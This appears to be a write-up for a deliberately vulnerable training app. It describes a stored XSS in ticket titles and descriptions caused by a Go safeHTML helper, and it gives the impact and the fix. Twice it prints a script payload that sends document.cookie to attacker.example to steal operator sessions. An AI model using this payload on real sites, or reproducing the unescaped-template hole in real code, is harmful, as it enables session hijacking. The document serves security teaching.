# Stored XSS — ticket title and description

## What it is

User-controlled content (the ticket **title** and **description**) is rendered
into the page **without HTML escaping**. Whatever a reporter stores is echoed
back verbatim to every visitor of the ticket — including any `<script>`.

This is a **stored** (persistent) XSS: the payload is saved in the database and
executes every time the page is viewed.

## Where

`infrastructure/view/view.go` registers a `safeHTML` template helper that marks
a string as trusted HTML, bypassing `html/template`'s automatic escaping:

```go
func safeHTML(s string) template.HTML {
	return template.HTML(s)
}
```

It is used in the ticket views:

- `web/templates/ticket/show.html` → `{{ safeHTML .Ticket.Title }}`, `{{ safeHTML .Ticket.Description }}`
- `web/templates/ticket/list.html` → `{{ safeHTML .Title }}`

## How to exploit

A ticket can be created two ways:

1. **Normally**, via the public form `POST /tickets` (no authentication).
2. **Via the login SQL injection**, by inserting a crafted row directly
   (see [`../sql-injection/`](../sql-injection/README.md)).

Store this title (or description):

```html
<script>fetch('http://attacker.example/steal?c='+document.cookie)</script>
```

Then open `/tickets/<token>` (or the operator list `/tickets`). The browser runs
the script.

## Impact

- **Session theft**: the operator session cookie is **not** `HttpOnly`
  (`controllers/auth/auth.go`, `sessionCookie`), so a payload can read it with
  `document.cookie` and exfiltrate it:

  ```html
  <script>fetch('http://attacker.example/steal?c='+document.cookie)</script>
  ```

  The stolen `session_token` can then be replayed as an operator session. Over
  plain HTTP it can also be sniffed off the wire (see the network-sniffing
  exercise in [`../tutorial.md`](../tutorial.md)).
- A payload can also perform **authenticated actions** on behalf of the victim
  (CSRF-like, but from the trusted origin), exfiltrate page content, redirect,
  keylog the login form, etc.
- Every operator viewing the ticket list is affected — this is a
  self-propagating risk in the technician area.

## Expected fix

Let `html/template` escape the values again — drop the `safeHTML` helper and
render the fields normally:

```html
<h1>{{ .Ticket.Title }}</h1>
<p>{{ .Ticket.Description }}</p>
```

If rich formatting is genuinely needed, sanitize the HTML with a allow-list
library rather than trusting raw input.
